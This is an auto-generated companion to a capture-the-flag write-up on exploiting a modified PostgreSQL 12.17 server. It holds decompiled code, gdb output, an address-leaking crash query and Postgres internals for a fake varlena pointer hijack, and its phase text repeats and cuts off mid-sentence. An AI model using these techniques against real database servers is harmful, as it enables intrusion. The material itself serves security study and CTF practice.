# pgsum

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6AF539144E7F1522`
> Repository: justcatthefish/ctf-writeups
> Original path: 2024-01-27-RWCTF/pgsum/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2024-01-27-RWCTF/pgsum/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** 2024 01 27 RWCTF
**Difficulty:** 

## Description

We have added sum support for string to postgresql! Try it out! Login the database with user ctf, password 123qwe!@#QWE.

## Concept

We are given with multiple files: After checking them we see that author wants us to pwn postgres 12.17 that was extended by custom functionality. Connecting to the remote gives us a possibility to run arbitrary SQL query, but we cannot create/modify anything. Unfortunately code changes weren't provided, so we need to figure them out ourselves. That's easy - just compile postgres using Dockerfile that author provided and do a binary diff: There were only two functions added - char_sum and varchar_sum. These functions are similar but... different. They simply sum values after attempting to convert them to doubles. Varchar one uses pg_detoast_datum and text_to_cstring functions. A bit of googl

## Objective

Reproduce the documented solution for pgsum and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Where is a bug?
- Where is a bug? (command 2)

## Tools

netcat, python, pwntools, gdb, file, docker

## Phases

### analysis: Analysis

We are given with multiple files: After checking them we see that author wants us to pwn postgres 12.17 that was extended by custom functionality. Connecting to the remote gives us a possibility to run arbitrary SQL query, but we cannot create/modify anything. Unfortunately code changes weren't provided, so we need to figure them out ourselves. That's easy - just compile postgres using Dockerfile that author provided and do a binary diff: There were only two functions added - char_sum and varcha

Documented artifact:
➜  ~/Downloads/pgsum tree                           
.
├── build
│   ├── build.sh
│   └── dockerfile
├── README.md
└── run
    ├── docker-entrypoint.sh
    ├── dockerfile
    ├── flag
    ├── init.sql
    ├── postgres-binary.tar.gz
    ├── readflag
    └── run.sh

**Expected:** we see that author wants us to pwn postgres 12.

### analysis: Analysis (command 2)

We are given with multiple files: After checking them we see that author wants us to pwn postgres 12.17 that was extended by custom functionality. Connecting to the remote gives us a possibility to run arbitrary SQL query, but we cannot create/modify anything. Unfortunately code changes weren't provided, so we need to figure them out ourselves. That's easy - just compile postgres using Dockerfile that author provided and do a binary diff: There were only two functions added - char_sum and varcha

```c
__int64 __fastcall char_sum(FunctionCallInfo fcinfo)
{
  bool isnull; // al
  Datum value; // rdx
  __int64 result; // rax

  isnull = fcinfo->args[1].isnull;
  if ( fcinfo->args[0].isnull )
  {
    if ( isnull )
    {
      fcinfo->isnull = 1;
      return 0LL;
    }
    *(double *)&result = (double)SLOBYTE(fcinfo->args[1].value);
  }
  else
  {
    value = fcinfo->args[0].value;
    if ( isnull )
      return (__int64)value;
    *(double *)&result = COERCE_DOUBLE(
                           ((__int64 (__fastcall *)(_QWORD, _QWORD, _QWORD, _QWORD))DirectFunctionCall2Coll)(
                             float8pl,
                             0LL,
                             value,
                             (double)SLOBYTE(fcinfo->args[1].value)));
  }
  return result;
}

__int64 __fastcall varchar_sum(FunctionCallInfo fcinfo)
{
  bool isnull; // al
  Datum value; // rbx
  unsigned __int8 *v4; // rax
  _BYTE *v5; // rax
  __int64 v6; // rax
  unsigned __int8 *v7; // rax
  _BYTE *v8; // rax

  isnull = fcinfo->args[1].isnull;
  if ( fcinfo->args[0].isnull )
  {
    if ( isnull )
    {
      fcinfo->isnull = 1;
      return 0LL;
    }
    v7 = (unsigned __int8 *)pg_detoast_datum(fcinfo->args[1].value);
    v8 = text_to_cstring(v7);
    return DirectFunctionCall1Coll(float8in, 0LL, v8);
  }
  else
  {
    value = fcinfo->args[0].value;
    if ( isnull )
      return (__int64)value;
    v4 = (unsigned __int8 *)pg_detoast_datum(fcinfo->args[1].value);
    v5 = text_to_cstring(v4);
    v6 = DirectFunctionCall1Coll(float8in, 0LL, v5);
    return DirectFunctionCall2Coll(float8pl, 0LL, value, v6);
  }
}
```

**Expected:** we see that author wants us to pwn postgres 12.

### analysis: Where is a bug?

It turns out that varchar_sum is used to sum values of types different from just varchar. char_sum function is not that interesting. We can lookup postgres functions using pg_proc table: We observe that sum functions related to types such as bpchar, text, and bytea also utilize the varchar_sum implementation. A quick look in the documentation reveals that bpchar is not a *toastable* type, so using varchar_sum for it is likely a bad idea... Setting a breakpoint at the beginning of varchar_sum con

Documented artifact:
postgres=> select proname,prosrc from pg_proc where prosrc in ('varchar_sum', 'char_sum');
   proname   |   prosrc    
-------------+-------------
 varchar_sum | varchar_sum
 text_sum    | varchar_sum
 bpchar_sum  | varchar_sum
 bytea_sum   | varchar_sum
 char_sum    | char_sum
(5 rows)

**Expected:** reveals that bpchar is not a *toastable* type, so using varchar_sum for it is likely a bad idea.

### analysis: Where is a bug? (command 2)

It turns out that varchar_sum is used to sum values of types different from just varchar. char_sum function is not that interesting. We can lookup postgres functions using pg_proc table: We observe that sum functions related to types such as bpchar, text, and bytea also utilize the varchar_sum implementation. A quick look in the documentation reveals that bpchar is not a *toastable* type, so using varchar_sum for it is likely a bad idea... Setting a breakpoint at the beginning of varchar_sum con

```c
0x556a617052e8     mov    rdi, qword ptr [rdi + 0x30]
 ► 0x556a617052ec     call   pg_detoast_datum                
        rdi: 0x556a637f81b0 ◂— 'AABBCCDD'
        rsi: 0x556a638b44e0 ◂— 0x2
        rdx: 0x556a638b40a0 ◂— 0x3ff0000000000000
        rcx: 0x556a638b4080 —▸ 0x556a638b4030 —▸ 0x556a617052c0 (varchar_sum) ◂— push rbx
```

**Expected:** reveals that bpchar is not a *toastable* type, so using varchar_sum for it is likely a bad idea.

### analysis: Where is a bug? (command 3)

It turns out that varchar_sum is used to sum values of types different from just varchar. char_sum function is not that interesting. We can lookup postgres functions using pg_proc table: We observe that sum functions related to types such as bpchar, text, and bytea also utilize the varchar_sum implementation. A quick look in the documentation reveals that bpchar is not a *toastable* type, so using varchar_sum for it is likely a bad idea... Setting a breakpoint at the beginning of varchar_sum con

```c
struct varlena
{
	char		vl_len_[4];		/* Do not touch this field directly! */
	char		vl_dat[FLEXIBLE_ARRAY_MEMBER];	/* Data content is here */
};

struct varlena *
pg_detoast_datum(struct varlena *datum)
{
	if (VARATT_IS_EXTENDED(datum))
		return heap_tuple_untoast_attr(datum);
	else
		return datum;
}
```

**Expected:** reveals that bpchar is not a *toastable* type, so using varchar_sum for it is likely a bad idea.

### exploitation: Exploitation

At this point there is no doubt that we can do *something* with fake varlena struct, but we don't know any memory addresses that postgres is using. Turns out that this was simpler than we thought. It is enough to crash postgres to get a nice stack trace: Good news is that connection wasn't closed, so when we execute next query the addresses will stay the same. ASLR leak? Done. Now is the harder part - memory write. Diving into a new, extensive codebase is no easy task. Our focus shifted towards

```c
postgres=> select bpchar_sum('1', '           AABBCCDD');
ERROR:  	/lib/x86_64-linux-gnu/libc.so.6(+0x1529a0) [0x7f4d470719a0]
	postgres: ctf postgres {target_ip}(36952) SELECT(text_to_cstring+0x58) [0x556a61708228]
	postgres: ctf postgres {target_ip}(36952) SELECT(varchar_sum+0x39) [0x556a617052f9]
	postgres: ctf postgres {target_ip}(36952) SELECT(+0x24ea80) [0x556a614cca80]
	postgres: ctf postgres {target_ip}(36952) SELECT(evaluate_expr+0x7a) [0x556a6157ca8a]
	postgres: ctf postgres {target_ip}(36952) SELECT(+0x2fec97) [0x556a6157cc97]
	postgres: ctf postgres {target_ip}(36952) SELECT(+0x2ff814) [0x556a6157d814]
	postgres: ctf postgres {target_ip}(36952) SELECT(expression_tree_mutator+0xc3) [0x556a61518933]
	postgres: ctf postgres {target_ip}(36952) SELECT(expression_tree_mutator+0x293) [0x556a61518b03]
	postgres: ctf postgres {target_ip}(36952) SELECT(eval_const_expressions+0x38) [0x556a6157e938]
	postgres: ctf postgres {target_ip}(36952) SELECT(+0x2e8d28) [0x556a61566d28]
	postgres: ctf postgres {target_ip}(36952) SELECT(subquery_planner+0x4d5) [0x556a6156d1c5]
	postgres: ctf postgres {target_ip}(36952) SELECT(standard_planner+0x103) [0x556a6156e7e3]
	postgres: ctf postgres {target_ip}(36952) SELECT(pg_plan_query+0x28) [0x556a6161c288]
	postgres: ctf postgres {target_ip}(36952) SELECT(pg_plan_queries+0x45) [0x556a6161c375]
	postgres: ctf postgres {target_ip}(36952) SELECT(+0x39e60d) [0x556a6161c60d]
	postgres: ctf postgres {target_ip}(36952) SELECT(PostgresMain+0x1785) [0x556a6161e335]
	postgres: ctf postgres {target_ip}(36952) SELECT(+0x32b3e2) [0x556a615a93e2]
	postgres: ctf postgres {target_ip}(36952) SELECT(PostmasterMain+0xc91) [0x556a615aa301]
	postgres: ctf postgres {target_ip}(36952) SELECT(main+0x483) [0x556a6133e6d3]
	/lib/x86_64-linux-gnu/libc.so.6(+0x271ca) [0x7f4d46f461ca]
	/lib/x86_64-linux-gnu/libc.so.6(__libc_start_main+0x85) [0x7f4d46f46285]
	postgres: ctf postgres {target_ip}(36952) SELECT(_start+0x21) [0x556a6133e791]
```

**Expected:** return freshly allocated memory filled with parsed data.

### exploitation: Exploitation (command 2)

At this point there is no doubt that we can do *something* with fake varlena struct, but we don't know any memory addresses that postgres is using. Turns out that this was simpler than we thought. It is enough to crash postgres to get a nice stack trace: Good news is that connection wasn't closed, so when we execute next query the addresses will stay the same. ASLR leak? Done. Now is the harder part - memory write. Diving into a new, extensive codebase is no easy task. Our focus shifted towards

```c
else if (VARATT_IS_EXTERNAL_EXPANDED(attr))
	{
		/*
		 * This is an expanded-object pointer --- get flat format
		 */
		ExpandedObjectHeader *eoh;
		Size		resultsize;

		eoh = DatumGetEOHP(PointerGetDatum(attr));
		resultsize = EOH_get_flat_size(eoh);
		result = (struct varlena *) palloc(resultsize);
		EOH_flatten_into(eoh, (void *) result, resultsize);
	}
```

**Expected:** return freshly allocated memory filled with parsed data.

### exploitation: Exploitation (command 3)

At this point there is no doubt that we can do *something* with fake varlena struct, but we don't know any memory addresses that postgres is using. Turns out that this was simpler than we thought. It is enough to crash postgres to get a nice stack trace: Good news is that connection wasn't closed, so when we execute next query the addresses will stay the same. ASLR leak? Done. Now is the harder part - memory write. Diving into a new, extensive codebase is no easy task. Our focus shifted towards

```c
typedef uintptr_t Datum;

#define PointerGetDatum(X) ((Datum) (X))

typedef Size (*EOM_get_flat_size_method) (ExpandedObjectHeader *eohptr);
typedef void (*EOM_flatten_into_method) (ExpandedObjectHeader *eohptr,
										 void *result, Size allocated_size);

typedef struct ExpandedObjectHeader ExpandedObjectHeader;

typedef struct ExpandedObjectMethods
{
	EOM_get_flat_size_method get_flat_size;
	EOM_flatten_into_method flatten_into;
} ExpandedObjectMethods;

typedef struct varatt_expanded
{
	ExpandedObjectHeader *eohptr;
} varatt_expanded;

ExpandedObjectHeader *
DatumGetEOHP(Datum d)
{
	varattrib_1b_e *datum = (varattrib_1b_e *) DatumGetPointer(d);
	varatt_expanded ptr;

	Assert(VARATT_IS_EXTERNAL_EXPANDED(datum));
	memcpy(&ptr, VARDATA_EXTERNAL(datum), sizeof(ptr));
	Assert(VARATT_IS_EXPANDED_HEADER(ptr.eohptr));
	return ptr.eohptr;
}

Size
EOH_get_flat_size(ExpandedObjectHeader *eohptr)
{
	return eohptr->eoh_methods->get_flat_size(eohptr);
}
```

**Expected:** return freshly allocated memory filled with parsed data.

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2024-01-27-RWCTF/pgsum/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2024-01-27-RWCTF/pgsum/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
